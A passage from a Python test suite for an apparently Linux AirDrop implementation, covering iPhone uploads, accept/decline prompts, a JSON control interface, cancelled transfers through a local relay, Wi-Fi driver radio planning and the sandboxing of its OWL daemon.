    """Measured 2026-11-12: six photos and a video picked together arrived under the
    iPhone's own folder trees ("Containers/Data/PluginKitPlugin/<UUID>/tmp/NSIRD_AirDrop_x/"
    and "Media/PhotoData/OutgoingTemp/PHMediaFormatConversionRequest-<UUID>/") and were
    saved as two folders named Containers and Media. The user wants the seven files."""
    rhome, _ = homes
    rx = Receiver(rhome, "--accept-all")
    try:
        plugin = "Containers/Data/PluginKitPlugin/62106086-43ED-42CB-81B4-BAB72CF52DB7/tmp"
        video_dir = "Media/PhotoData/OutgoingTemp/PHMediaFormatConversionRequest-453048FD-117C-4F62-BF48-E2157C8A266A"
        items = {f"{plugin}/NSIRD_AirDrop_8QSEsJ/IMG_1616.HEIC": os.urandom(120_000),
                 f"{plugin}/NSIRD_AirDrop_sARht4/IMG_1604.HEIC": os.urandom(90_000),
                 f"{video_dir}/IMG_1606.MOV": os.urandom(400_000)}
        tid = "04002A3B-0000-4000-8000-00000000CCCC"
        cpio = _odc(".", b"", 0o040711)
        made = set()
        for path, data in sorted(items.items()):
            parts = path.split("/")
            for n in range(1, len(parts)):
                folder = "/".join(parts[:n])
                if folder not in made:
                    made.add(folder)
                    cpio += _odc(f"./{folder}", b"", 0o040755)
            cpio += _odc(f"./{path}", data)
            if path.endswith(".HEIC"):  # the AppleDouble sidecar iOS adds next to each photo
                cpio += _odc(f"./{'/'.join(parts[:-1])}/._{parts[-1]}", os.urandom(1830))
        cpio += _odc("TRAILER!!!", b"", 0)
        files = [{"FileName": path.rsplit("/", 1)[1], "FileType": "public.data", "FileSize": len(data),
                  "FileBomPath": f"./{path}", "FileIsDirectory": False} for path, data in items.items()]
        apple = [("User-Agent", "AirDrop/1.0"), ("Connection", "keep-alive"), ("Transfer-Encoding", "chunked")]
        ask = _plist({"SenderComputerName": "TestPhone", "SenderModelName": "iPhone", "SenderID": "5f4e3d2c1b0a",
                          "BundleID": "com.apple.mobileslideshow", "TransferID": {"id": tid},
                          "TransferType": {"files": {}}, "Items": [], "Files": files})
        s = _raw_conn(rx.port)
        s.settimeout(10)
        _chunked_post(s, "/Ask", ask, apple)
        assert _read_response(s)[0] == 200
        _chunked_post(s, "/Upload", _dvzip(cpio), [
            ("User-Agent", "AirDrop/1.0"), ("TotalBytes", str(sum(map(len, items.values())))),
            ("Content-Type", "application/x-dvzip"), ("TransferID", tid),
            ("Connection", "keep-alive"), ("Transfer-Encoding", "chunked")], finish=False)
        assert _read_response(s)[0] == 200
        s.close()
        assert _wait_for(lambda: len(list(rx.downloads.iterdir())) == 3)
    finally:
        rx.stop()
    assert sorted(p.name for p in rx.downloads.iterdir()) == ["IMG_1604.HEIC", "IMG_1606.MOV", "IMG_1616.HEIC"]
    for path, data in items.items():
        assert (rx.downloads / path.rsplit("/", 1)[1]).read_bytes() == data


def test_enter_alone_does_not_decline(homes, tree):
    """2026-11-12: a bare Enter at "Accept?" counted as no. The question is asked again
    instead, and the transfer the user then accepts arrives."""
    rhome, shome = homes
    rx = Receiver(rhome, "--ask")
    try:
        p = subprocess.Popen(SENDER_CLI + ["send", "--peer", f"[::1]:{rx.port}", "--name", "Test Mac",
                                    str(tree / "movie.mp4")],
                             env=_env(shome), stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
        time.sleep(1.0)
        rx.answer("")
        time.sleep(0.5)
        rx.answer("y")
        _, err = p.communicate(timeout=30)
        assert p.returncode == 0, err
    finally:
        _, err = rx.stop()
    assert err.count("Accept?") == 2
    assert "Declined" not in err
    assert (rx.downloads / "movie.mp4").exists()


def test_iphone_closes_connection_on_ask_reads_as_declined_not_a_failure(homes, tmp_path):
    """2026-11-12: an iPhone whose user taps Decline (or has AirDrop off, or is rate
    limiting us) drops the connection instead of answering /Ask. The sender says it
    was declined, exits with the declined code, and does not retry /Ask."""
    import threading
    receiver_home, sender_home = homes
    rx = Receiver(receiver_home)
    key, crt = tmp_path / "k.pem", tmp_path / "c.pem"
    subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", str(key),
                    "-out", str(crt), "-subj", "/CN=iphone", "-days", "1"], check=True, capture_output=True)
    sctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    sctx.load_cert_chain(crt, key)
    cctx = ssl.create_default_context()
    cctx.check_hostname, cctx.verify_mode = False, ssl.CERT_NONE
    srv = socket.create_server(("::1", 0), family=socket.AF_INET6)
    asks = []

    def relay(conn, up):
        # One thread polling both ends: an SSL socket must not be read and written from two
        # threads at once, and select() misses records OpenSSL has already pulled in.
        import time
        other = {conn: up, up: conn}
        reading = [conn, up]
        for s in reading:
            s.settimeout(0.02)
        deadline = time.monotonic() + 30
        try:
            while reading and time.monotonic() < deadline:
                for s in list(reading):
                    try:
                        d = s.recv(65536)
                    except (socket.timeout, ssl.SSLWantReadError):
                        continue
                    if d:
                        other[s].sendall(d)
                    else:
                        reading.remove(s)
                        other[s].shutdown(socket.SHUT_WR)  # pass the end on; the reply may still be coming
        except OSError:
            pass
        finally:
            for s in (conn, up):
                s.close()

    def handle(raw):
        # One thread per connection: a sender with two connections open must not wait on the first.
        try:
            conn = sctx.wrap_socket(raw, server_side=True)
            first = conn.recv(65536)
        except OSError:
            return
        if b"/Ask" in first:
            asks.append(1)
            conn.close()  # no HTTP status at all
            return
        up = cctx.wrap_socket(socket.create_connection(("::1", rx.port)), server_hostname="x")
        up.sendall(first)
        relay(conn, up)

    def serve():
        while True:
            try:
                raw, _ = srv.accept()
            except OSError:
                return
            threading.Thread(target=handle, args=(raw,), daemon=True).start()

    threading.Thread(target=serve, daemon=True).start()
    try:
        photo = tmp_path / "photo.jpg"
        photo.write_bytes(os.urandom(10_000))
        r = send(sender_home, srv.getsockname()[1], str(photo), timeout=40)
    finally:
        srv.close()
        rx.stop()
    assert "declined" in r.stderr and "request failed" not in r.stderr, r.stderr
    assert r.returncode != 1, r.stderr
    assert len(asks) == 1, "a decline must not be retried"


def test_message_we_do_not_implement_gets_the_status_the_user_chose(homes):
    """E5.4/E5.7 knob: with AIRDROP_UNKNOWN_STATUS=200 a message we do not implement
    (here /Hello) is answered 200 with an empty plist instead of 400, lands in the dump,
    and the same connection goes on to a normal /Discover."""
    import json
    rhome, _ = homes
    apple = [("User-Agent", "AirDrop/1.0"), ("Connection", "keep-alive"), ("Transfer-Encoding", "chunked")]
    dumpdir = rhome / "dumps"
    rx = Receiver(rhome, "--accept-all", "--dump", str(dumpdir), env={"AIRDROP_UNKNOWN_STATUS": "200"})
    try:
        with _raw_conn(rx.port) as s:
            s.settimeout(10)
            _chunked_post(s, "/Hello", _plist({"FeatureFlags": 1, "ContextType": "unknown"}), apple)
            status, body = _read_response(s)
            assert status == 200 and _unplist(body) == {}
            _chunked_post(s, "/Discover", _plist({"DeviceSupportFlags": RECEIVER_FLAGS}), apple)
            status, body = _read_response(s)
            assert status == 200 and _unplist(body)["ReceiverComputerName"] == "Linux Box"
    finally:
        _, err = rx.stop()
    hello = json.loads(next(next(dumpdir.iterdir()).glob("*-Hello.json")).read_text())
    assert hello["plist"]["FeatureFlags"] == 1 and hello["our_status"] == 200
    assert "/Hello" in err and "answered 200" in err, err


def test_sender_stops_or_delays_the_upload_when_user_sets_experiment(homes, tmp_path):
    """E5.8/E5.9 knobs: the sender starts the upload late, or stops it part-way on
    purpose. Late still arrives intact; stopped says so, fails, and the receiver keeps
    nothing of the cut-off file."""
    receiver_home, sender_home = homes
    big = tmp_path / "clip.mov"
    big.write_bytes(os.urandom(12 * 1024 * 1024))
    small = tmp_path / "note.txt"
    small.write_text("hello\n")
    rx = Receiver(receiver_home, "--accept-all")
    try:
        cmd = SENDER_CLI + ["send", "--peer", f"[::1]:{rx.port}", "--name", "Test Mac"]
        t0 = time.monotonic()
        late = subprocess.run(cmd + [str(small)], env={**_env(sender_home), "AIRDROP_SEND_UPLOAD_DELAY": "1.5"},
                              capture_output=True, text=True, timeout=60)
        assert late.returncode == 0, late.stderr
        assert time.monotonic() - t0 >= 1.4 and "late" in late.stdout
        assert _wait_for(lambda: (rx.downloads / "note.txt").is_file())
        assert (rx.downloads / "note.txt").read_text() == "hello\n"

        cut = subprocess.run(cmd + [str(big)], env={**_env(sender_home), "AIRDROP_SEND_CANCEL_AT": "30"},
                             capture_output=True, text=True, timeout=60)
        assert cut.returncode != 0 and "stopped on purpose" in cut.stdout + cut.stderr, cut.stdout + cut.stderr
        assert _wait_for(lambda: [p.name for p in rx.downloads.iterdir()] == ["note.txt"], 20), \
            f"left behind: {[p.name for p in rx.downloads.iterdir()]}"
    finally:
        _, err = rx.stop()
    assert "Traceback" not in err, err


# ---- --json: what a desktop shell drives -----------------------------------------------

import json  # noqa: E402
import threading  # noqa: E402


class JsonCli:
    """`airdrop --json ...` with its events collected as they arrive and commands sent as
    JSON lines, the way a desktop shell drives it."""

    def __init__(self, home: Path, cli: list[str], *args: str, env: dict | None = None) -> None:
        self.home = home
        self.proc = subprocess.Popen(cli + ["--json", *args], env={**_env(home), **(env or {})}, stdin=subprocess.PIPE,
                                     stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
        self.events: list[dict] = []
        self.bad: list[str] = []
        self._lock = threading.Lock()
        threading.Thread(target=self._read, daemon=True).start()

    def _read(self) -> None:
        for line in self.proc.stdout:
            try:
                ev = json.loads(line)
            except ValueError:
                self.bad.append(line)  # stdout must carry nothing but events
                continue
            with self._lock:
                self.events.append(ev)

    @property
    def downloads(self) -> Path:
        return self.home / "Downloads" / "AirDrop"

    def send(self, **command) -> None:
        self.proc.stdin.write(json.dumps(command) + "\n")
        self.proc.stdin.flush()

    def seen(self, event: str, **match) -> list[dict]:
        with self._lock:
            return [e for e in self.events if e["event"] == event and all(e.get(k) == v for k, v in match.items())]

    def wait(self, event: str, timeout: float = 20, **match) -> dict:
        assert _wait_for(lambda: self.seen(event, **match), timeout), \
            f"no {event} {match}; got {self.events}; stderr so far unknown"
        return self.seen(event, **match)[0]

    def close(self) -> tuple[int, str]:
        """Close stdin the way the shell going away does; the command must stop by itself."""
        try:
            self.proc.stdin.close()
        except BrokenPipeError:
            pass
        code = self.proc.wait(timeout=15)
        return code, self.proc.stderr.read()


def _json_receiver(home: Path, *extra: str) -> tuple[JsonCli, int]:
    rx = JsonCli(home, CLI, "receive", "--no-link", "--port", "0", "--name", "Linux Box", *extra)
    port = rx.wait("visible")["port"]
    return rx, port


def _json_sender(home: Path, port: int, **kw) -> tuple[JsonCli, dict]:
    tx = JsonCli(home, SENDER_CLI, "send", "--peer", f"[::1]:{port}", "--name", "Test Mac", "-t", "30", **kw)
    return tx, tx.wait("peer")


def test_shell_sends_and_user_accepts_then_always_then_known_sender_goes_straight_in(homes, tree):
    """The shell keeps one send session: it picks the receiver three times. The user accepts
    the first, says always to the second; the third is not asked about at all."""
    rhome, shome = homes
    rx, port = _json_receiver(rhome, "--ask")
    tx, peer = _json_sender(shome, port)
    try:
        assert peer["name"] == "Linux Box" and peer["available"] is True
        tx.send(pick=peer["id"], paths=[str(tree / "movie.mp4")])
        ask = rx.wait("ask")
        assert ask["sender"] == "Test Mac" and ask["asking"] is True and ask["known"] is False
        assert ask["files"] == [{"name": "movie.mp4", "uti": "public.mpeg-4", "size": 12 * 1024 * 1024 + 123, "dir": False}]
        assert ask["total"] == 12 * 1024 * 1024 + 123 and ask["timeout"] == 60
        rx.send(answer="accept", id=ask["id"])
        sent = tx.wait("transfer", phase="done")
        got = rx.wait("transfer", phase="done", id=ask["id"])
        assert got["saved"] == [str(rx.downloads / "movie.mp4")] and got["bytes"] == 12 * 1024 * 1024 + 123
        assert rx.seen("answered", id=ask["id"])[0]["by"] == "user"
        done = [e["done"] for e in tx.seen("progress", id=sent["id"])]
        assert done and done == sorted(done) and done[-1] == 12 * 1024 * 1024 + 123

        tx.send(pick=peer["id"], paths=[str(tree / "Holiday Photos")])
        assert _wait_for(lambda: len(rx.seen("ask")) == 2, 20)
        ask2 = rx.seen("ask")[1]
        assert ask2["files"][0]["dir"] is True
        rx.send(answer="always", id=ask2["id"])
        rx.wait("transfer", phase="done", id=ask2["id"])

        tx.send(pick=peer["id"], url="https://example.com/a?b=1")
        assert _wait_for(lambda: len(rx.seen("ask")) == 3, 20)
        ask3 = rx.seen("ask")[2]
        assert ask3["known"] is True and ask3["asking"] is False and ask3["urls"] == ["https://example.com/a?b=1"]
        assert rx.wait("link", id=ask3["id"])["url"] == "https://example.com/a?b=1"
        assert _wait_for(lambda: len(tx.seen("transfer", phase="done")) == 3, 20)
        tx.send(done=True)
        assert tx.proc.wait(timeout=15) == 0
    finally:
        tcode, terr = tx.close()
        rcode, rerr = rx.close()
    assert rcode == 130, rerr  # stdin closed = stopped, as with Ctrl-C
    assert not rx.bad and not tx.bad, (rx.bad, tx.bad)
    assert _same_tree(tree / "Holiday Photos", rx.downloads / "Holiday Photos")
    assert "Traceback" not in rerr + terr


def test_shell_user_declines_or_lets_the_question_time_out(homes, tree):
    rhome, shome = homes
    rx, port = _json_receiver(rhome, "--ask", "--ask-timeout", "2")
    tx, peer = _json_sender(shome, port)
    try:
        tx.send(pick=peer["id"], paths=[str(tree / "movie.mp4")])
        ask = rx.wait("ask")
        rx.send(answer="decline", id=ask["id"])
        assert tx.wait("transfer", phase="declined")["message"]
        assert rx.seen("answered", id=ask["id"])[0]["decision"] == "decline"

        tx.send(pick=peer["id"], paths=[str(tree / "movie.mp4")])
        assert _wait_for(lambda: len(rx.seen("answered")) == 2, 20)
        assert rx.seen("answered")[1] == {"event": "answered", "id": rx.seen("ask")[1]["id"], "by": "timeout", "decision": "decline"}
        assert _wait_for(lambda: len(tx.seen("transfer", phase="declined")) == 2, 20)
        # Answering after the timeout changes nothing.
        rx.send(answer="accept", id=rx.seen("ask")[1]["id"])
        time.sleep(0.5)
    finally:
        tx.close()
        _, rerr = rx.close()
    assert not rx.downloads.exists() or not any(rx.downloads.iterdir())
    assert "Traceback" not in rerr


def test_shell_cancels_a_send_mid_upload_and_receiver_keeps_nothing(homes, tmp_path):
    rhome, shome = homes
    big = tmp_path / "big.mov"
    with open(big, "wb") as f:
        f.truncate(128 << 20)
    rx, port = _json_receiver(rhome, "--accept-all")

    # Put backpressure on the encrypted stream after 1 MiB. Loopback can write
    # hundreds of MB to /tmp before even the first 200 ms progress event.
    import select
    proxy = socket.create_server(("::1", 0), family=socket.AF_INET6)
    paused = threading.Event()
    resume = threading.Event()

    def relay():
        for _ in range(3):  # Discover, cancelled upload, next pick
            try:
                with proxy.accept()[0] as sender, socket.create_connection(("::1", port)) as receiver:
                    sent = 0
                    while ready := select.select([sender, receiver], [], [], 20)[0]:
                        source = ready[0]
                        data = source.recv(65536)
                        if not data:
                            break
                        if source is sender:
                            receiver.sendall(data)
                            sent += len(data)
                            if sent >= 1 << 20 and not paused.is_set():
                                paused.set()
                                if not resume.wait(20):
                                    return
                        else:
                            sender.sendall(data)
            except (ConnectionResetError, BrokenPipeError):
                continue  # aborting a TLS connection may reset TCP

    threading.Thread(target=relay, daemon=True).start()
    tx, peer = _json_sender(shome, proxy.getsockname()[1])
    try:
        tx.send(pick=peer["id"], paths=[str(big)])
        first = tx.wait("transfer", phase="sending")
        rx.wait("transfer", phase="receiving")
        assert paused.wait(10)
        tx.send(cancel=first["id"])
        assert tx.wait("transfer", phase="cancelled")["id"] == first["id"]
        resume.set()
        assert rx.wait("transfer", phase="failed")["message"]
        # The session stays usable: the next pick still sends.
        small = tmp_path / "note.txt"
        small.write_text("still here\n")
        tx.send(pick=peer["id"], paths=[str(small)])
        tx.wait("transfer", phase="done")
    finally:
        resume.set()
        proxy.close()
        tx.close()
        rx.close()
    assert [p.name for p in rx.downloads.iterdir()] == ["note.txt"]


def test_shell_gets_clear_errors_for_bad_picks(homes, tmp_path):
    rhome, shome = homes
    rx, port = _json_receiver(rhome, "--accept-all")
    tx, peer = _json_sender(shome, port)
    try:
        tx.send(pick=peer["id"], paths=["relative/path.txt"])
        assert tx.wait("error", code="input")["message"]
        tx.send(pick="fe80::dead%awdl0", paths=[str(tmp_path)])
        assert _wait_for(lambda: len(tx.seen("error", code="input")) == 2)
        tx.proc.stdin.write("not json\n")
        tx.proc.stdin.flush()
        assert _wait_for(lambda: len(tx.seen("error", code="input")) == 3)
    finally:
        code, err = tx.close()
        rx.close()
    assert code == 0 and not tx.bad, err


# ---- the radio session's decisions, without a radio -------------------------------------------
#
# `airdrop-helper plan` answers what `up` would do on a machine: the Wi-Fi driver's profile, how
# peers become stations of the hidden access point, the GO's beacon, OWL's command line. It reads
# /sys under --root, so each test builds the /sys of a laptop with one card and driver build.

HELPER = Path(os.environ["AIRDROP_HELPER_BIN"]) if os.environ.get("AIRDROP_HELPER_BIN") else _BUILT.parent / "airdrop-helper"

# Every option our OWL patch adds, by the usage string the helper looks for.
_OWL_USAGE = [b"-P wants 500..60000", b"DPS: single band", b"HT caps: 40 MHz", b"VHT caps: 80 MHz", b"-E wants 0..7",
              b"real-time bit set", b"DPS: infra channel", b"auto / auto-ht", b"-r wants", b"Block Ack: accepting",
              b"-p wants 1..100", b"Block Ack probe: asking", b"stations without Block Ack", b"stations: peers we send to",
              b"-M wants 1..1000", b"-W wants 65536..16777216", b"-Z wants kill|log|off"]


def _laptop(tmp: Path, driver: str, module: str | None = None, loaded: str | None = None, on_disk: str | None = None,
            params: tuple[str, ...] = ()) -> Path:
    """A /sys with wlan0 bound to `driver`; `module` (default: the driver) loaded with srcversion
    `loaded` and these parameters; `on_disk`: what modinfo says the installed module is."""
    root = tmp / f"root-{driver}-{len(list(tmp.iterdir()))}"
    drivers = root / "sys/bus/pci/drivers" / driver
    drivers.mkdir(parents=True)
    dev = root / "sys/class/net/wlan0/device"
    dev.mkdir(parents=True)
    (dev / "driver").symlink_to(drivers)
    mod = root / "sys/module" / (module or driver)
    if loaded:
        mod.mkdir(parents=True, exist_ok=True)
        (mod / "srcversion").write_text(loaded + "\n")
    for p in params:
        (mod / "parameters").mkdir(parents=True, exist_ok=True)
        (mod / "parameters" / p).write_text("0\n")
    if on_disk:
        (root / "modinfo").mkdir()
        (root / "modinfo" / f"{module or driver}.srcversion").write_text(on_disk + "\n")
    return root


def plan(tmp: Path, root: Path, *flags: str, owl_usage: list[bytes] = _OWL_USAGE) -> dict:
    owl = tmp / "owl"
    owl.write_bytes(b"\0".join([b"OWL"] + owl_usage))
    r = subprocess.run([str(HELPER), "plan", "--root", str(root), "--owl", str(owl), "--iface", "wlan0", *flags],
                       capture_output=True, text=True, timeout=10)
    assert r.returncode == 0, r.stdout + r.stderr
    out = json.loads(r.stdout)
    out["argv"] = " ".join(out["owl"]["argv"][1:])
    return out


def test_mediatek_with_our_driver_build_sends_aggregated_and_receives_as_before(tmp_path):
    root = _laptop(tmp_path, "mt7921e", loaded="879D8C53AAAAAAAAAAAAAAA", on_disk="11E475D5AAAAAAAAAAAAAAA",
                   params=("awdl_ba", "awdl_bw"))
    send = plan(tmp_path, root, "--mode", "borrow", "--tx-agg")
    assert send["stations"] == "block_ack" and "-G awdlgo" in send["argv"]
    assert send["full_beacon"] and send["beacon_vht_ampdu_exp"] == 7
    assert "-r auto-ht" in send["argv"] and "-V" in send["argv"].split()
    assert send["profile"]["agg_param"] == "/sys/module/mt7921e/parameters/awdl_ba"
    receive = plan(tmp_path, root, "--mode", "borrow")
    assert receive["stations"] == "none" and "-G" not in receive["argv"] and not receive["full_beacon"]


def test_mediatek_stock_driver_sends_slowly_and_says_so(tmp_path):
    root = _laptop(tmp_path, "mt7921e", loaded="11E475D5AAAAAAAAAAAAAAA", on_disk="11E475D5AAAAAAAAAAAAAAA")
    p = plan(tmp_path, root, "--mode", "borrow", "--tx-agg")
    assert "-r auto " in p["argv"] + " " and p["stations"] == "none"
    assert any("stock Wi-Fi driver" in n for n in p["owl"]["notices"])
    assert "no awdl_ba" in p["stations_why"]


def test_mediatek_ht_build_without_aggregation_keeps_ht_rates(tmp_path):
    root = _laptop(tmp_path, "mt7921e", loaded="199C7E82F589E3F103CBEC5", on_disk="11E475D5AAAAAAAAAAAAAAA")
    p = plan(tmp_path, root, "--mode", "borrow", "--tx-agg")
    assert "-r auto-ht" in p["argv"] and p["stations"] == "none" and not p["owl"]["notices"]


def test_realtek_stock_driver_registers_the_iphone_without_block_ack(tmp_path):
    root = _laptop(tmp_path, "rtw89_8852be")
    for flags in (["--mode", "borrow"], ["--mode", "borrow", "--tx-agg"]):
        p = plan(tmp_path, root, *flags)
        assert p["stations"] == "plain" and "-g awdlgo" in p["argv"] and "-G" not in p["argv"]
        assert "-r auto-ht" in p["argv"] and not p["full_beacon"]


def test_realtek_with_our_build_aggregates_every_session_with_a_full_beacon(tmp_path):
    root = _laptop(tmp_path, "rtw89_8852be", module="rtw89_core", loaded="X", params=("awdl_ba",))
    p = plan(tmp_path, root, "--mode", "borrow")
    assert p["stations"] == "block_ack" and "-G awdlgo" in p["argv"] and p["full_beacon"]
    exp3 = plan(tmp_path, root, "--mode", "borrow", "--vht-ampdu-exp", "3")
    assert "-E 3" in exp3["argv"] and exp3["beacon_vht_ampdu_exp"] == 3


def test_other_cards_get_ht_rates_and_single_frames(tmp_path):
    root = _laptop(tmp_path, "iwlwifi")
    p = plan(tmp_path, root, "--mode", "borrow", "--tx-agg")
    assert p["stations"] == "none" and "-r auto-ht" in p["argv"] and "iwlwifi" in p["stations_why"]


def test_an_older_owl_gets_only_the_options_it_knows(tmp_path):
    root = _laptop(tmp_path, "rtw89_8852be", module="rtw89_core", loaded="X", params=("awdl_ba",))
    old = [u for u in _OWL_USAGE if u not in (b"-E wants 0..7", b"stations: peers we send to")]
    p = plan(tmp_path, root, "--mode", "borrow", "--vht-ampdu-exp", "5", owl_usage=old)
    assert "-E" not in p["argv"].split() and "-G" not in p["argv"].split()
    assert p["beacon_vht_ampdu_exp"] == 3  # what an OWL without -E claims
    assert any("no -G" in w for w in p["owl"]["warnings"]) and any("no -E" in w for w in p["owl"]["warnings"])


def test_send_buffer_experiment_reaches_owl_only_when_asked(tmp_path):
    root = _laptop(tmp_path, "rtw89_8852be")
    assert "-W" not in plan(tmp_path, root, "--mode", "borrow")["argv"].split()
    assert "-W 1048576" in plan(tmp_path, root, "--mode", "borrow", "--owl-sndbuf", "1048576")["argv"]


def _owl_account():
    """Who the helper should pick on this machine: airdrop-owl if the user database has it
    (packaging/airdrop-owl.sysusers), else the shared nobody."""
    import pwd

    try:
        e = pwd.getpwnam("airdrop-owl")
        if e.pw_uid and e.pw_gid:
            return "airdrop-owl", e.pw_uid, e.pw_gid
    except KeyError:
        pass
    try:
        e = pwd.getpwnam("nobody")
        if e.pw_uid and e.pw_gid:
            return "nobody", e.pw_uid, e.pw_gid
    except KeyError:
        pass
    return "nobody", 65534, 65534


def test_owl_runs_as_its_own_user_and_drops_to_net_admin_under_the_allow_list(tmp_path):
    # docs/OWL-SECURITY.md: started as airdrop-owl (nobody, with a warning, where it does not
    # exist) with two capabilities, CAP_NET_ADMIN only once running (-U), the system-call
    # allow-list in kill mode unless asked otherwise (-Z).
    root = _laptop(tmp_path, "mt7921e")
    p = plan(tmp_path, root, "--mode", "borrow")
    argv, box = p["argv"].split(), p["owl"]["sandbox"]
    assert "-U" in argv and "-Z kill" in p["argv"]
    user, uid, gid = _owl_account()
    assert (box["user"], box["uid"], box["gid"]) == (user, uid, gid)
    assert any("no user airdrop-owl" in w for w in p["owl"]["warnings"]) == (user == "nobody")
    assert box["caps_start"] == ["CAP_NET_ADMIN", "CAP_NET_RAW"]
    assert box["caps_running"] == ["CAP_NET_ADMIN"] and box["seccomp"] == "kill" and box["max_files"] == 64
    assert "-Z log" in plan(tmp_path, root, "--mode", "borrow", "--owl-seccomp", "log")["argv"]
    off = plan(tmp_path, root, "--mode", "borrow", "--owl-seccomp", "off")
    assert "-Z" not in off["argv"].split() and "-U" in off["argv"].split()
    as_root = plan(tmp_path, root, "--mode", "borrow", "--owl-root")["owl"]
    assert (as_root["sandbox"]["user"], as_root["sandbox"]["uid"]) == ("root", None)
    assert not any("no user airdrop-owl" in w for w in as_root["warnings"])
    # an OWL from before the sandbox: no -U/-Z, a warning, and still not root
    old = plan(tmp_path, root, "--mode", "borrow", owl_usage=[u for u in _OWL_USAGE if u != b"-Z wants kill|log|off"])
    assert "-U" not in old["argv"].split() and "-Z" not in old["argv"].split()
    assert any("no -U/-Z" in w for w in old["owl"]["warnings"]) and old["owl"]["sandbox"]["seccomp"] == "unsupported"
    assert old["owl"]["sandbox"]["user"] == user


def _kernel(root: Path, release: str) -> Path:
    (root / "proc/sys/kernel").mkdir(parents=True, exist_ok=True)
    (root / "proc/sys/kernel/osrelease").write_text(release + "\n")
    return root


def test_shared_mode_never_registers_stations(tmp_path):
    root = _kernel(_laptop(tmp_path, "mt7921e"), "7.2.5-1-tuf")
    p = plan(tmp_path, root, "--mode", "shared", "--channel", "36", "--tx-agg")
    assert p["stations"] == "none" and p["mode"] == "shared" and "-H" not in p["argv"].split()
    assert p["active_monitor"] is True and "-i awdlact" in p["argv"]


def _refused(tmp: Path, root: Path, *flags: str) -> str:
    owl = tmp / "owl"
    owl.write_bytes(b"\0".join([b"OWL"] + _OWL_USAGE))
    r = subprocess.run([str(HELPER), "plan", "--root", str(root), "--owl", str(owl), "--iface", "wlan0", *flags],
                       capture_output=True, text=True, timeout=10)
    assert r.returncode == 1, r.stdout + r.stderr
    out = json.loads(r.stdout)
    assert out["state"] == "error"
    return out["message"]


def test_shared_mode_is_refused_without_an_active_monitor(tmp_path):
    # Linux 7.3 (commit 6f6c9800e54c) took active monitor from MT792x; rtw89 never had it.
    mt73 = _kernel(_laptop(tmp_path, "mt7921e"), "7.3.7-2-cachyos")
    message = _refused(tmp_path, mt73, "--mode", "shared", "--channel", "149")
    assert "--mode borrow" in message and "6f6c9800e54c" in message
    assert "no active monitor" in _refused(tmp_path, _laptop(tmp_path, "rtw89_8852be"), "--mode", "shared", "--channel", "36")
    # --radio plain asks for shared without one (experiments): allowed, OWL on awdlmon
    plain = plan(tmp_path, mt73, "--mode", "shared", "--channel", "149", "--radio", "plain")
    assert plain["mode"] == "shared" and "-i awdlmon" in plain["argv"]
    # borrow runs on awdlmon and lets the hidden access point acknowledge
    borrow = plan(tmp_path, mt73, "--mode", "borrow")
    assert borrow["active_monitor"] is False and "-i awdlmon" in borrow["argv"] and "6f6c9800e54c" in borrow["active_monitor_why"]


def test_auto_shares_only_where_the_card_can(tmp_path):
    mt72 = _kernel(_laptop(tmp_path, "mt7921e"), "7.2.5")
    mt73 = _kernel(_laptop(tmp_path, "mt7921e"), "7.3.7")
    assert plan(tmp_path, mt72, "--mode", "borrow", "--station", "149")["auto"]["mode"] == "shared"
    auto = plan(tmp_path, mt73, "--mode", "borrow", "--station", "149")["auto"]
    assert auto["mode"] == "borrow" and "active monitor" in auto["why"]
    assert plan(tmp_path, mt72, "--mode", "borrow", "--station", "36")["auto"]["mode"] == "borrow"
    assert plan(tmp_path, mt72, "--mode", "borrow")["auto"]["mode"] == "borrow"  # not connected


# ---- the client's link, with a scripted helper ----------------------------------------------
#
# AIRDROP_PKEXEC stands in for pkexec and AIRDROP_HELPER names the helper: a script that says
# what a real helper would, so the client's handling of a failed start is checked as a shell sees it.

_FAKE_HELPER = """#!/usr/bin/env python3
# HELPER_API = 11
import json, os, sys
for line in json.loads(os.environ.get("FAKE_HELPER_LINES", "[]")):
    print(json.dumps(line), flush=True)
    if line["state"] == "up":
        sys.stdin.read()
        print(json.dumps({"state": "down"}), flush=True)
        sys.exit(0)
sys.exit(int(os.environ.get("FAKE_HELPER_EXIT", "1")))
"""


def _scripted_link(tmp: Path, lines: list[dict], pkexec_exit: int | None = None) -> dict:
    helper = tmp / "fake-helper"
    helper.write_text(_FAKE_HELPER)
    helper.chmod(0o755)
    pkexec = tmp / "fake-pkexec"
    pkexec.write_text("#!/bin/sh\nexec \"$@\"\n" if pkexec_exit is None else f"#!/bin/sh\nexit {pkexec_exit}\n")
    pkexec.chmod(0o755)
    return {"AIRDROP_PKEXEC": str(pkexec), "AIRDROP_HELPER": str(helper), "FAKE_HELPER_LINES": json.dumps(lines)}


@pytest.mark.parametrize(("shape", "cadence", "flags"),
                         [("", "", ""), ("", "rfc", ""), ("v1", "v1", "0x3FB"), ("zeroconf", "zeroconf", "0x1B3FB")])
def test_mdns_to_consent_and_saved_file(tmp_path, shape, cadence, flags):
    """Only lo exists here. A local multicast route delivers even with IPV6_MULTICAST_LOOP off."""
    import shutil
    import sys
    if not shutil.which("unshare") or not shutil.which("ip"):
        pytest.skip("needs unshare and iproute2")
    setup = """
        ip link set lo up multicast on
        ip -6 addr add fe80::1234/64 dev lo nodad
        ip -6 route add local ff02::fb/128 dev lo src fe80::1234
    """
    # Check privileges separately. A CLI failure after setup must fail the test.
    ns = ["unshare", "-rn", "sh", "-ec"]
    check = """
import socket, struct
with socket.socket(socket.AF_INET6, socket.SOCK_DGRAM) as sock:
    group = "ff02::fb"
    idx = socket.if_nametoindex("lo")
    sock.settimeout(1)
    sock.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_MULTICAST_LOOP, 0)
    sock.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_JOIN_GROUP, socket.inet_pton(socket.AF_INET6, group) + struct.pack("I", idx))
    sock.bind((group, 5353, 0, idx))
    sock.sendto(b"test", (group, 5353, 0, idx))
    assert sock.recv(4) == b"test"
"""
    probe = subprocess.run(ns + [setup + 'exec "$@"', "probe", sys.executable, "-c", check],
                           capture_output=True, text=True, timeout=5)
    if probe.returncode:
        pytest.skip(f"isolated IPv6 multicast unavailable: {probe.stderr.strip()}")
    run = "import sys; sys.path.insert(0, sys.argv[1]); import test_e2e_transfer as t; t._mdns_transfer(t.Path(sys.argv[2]), *sys.argv[3:])"
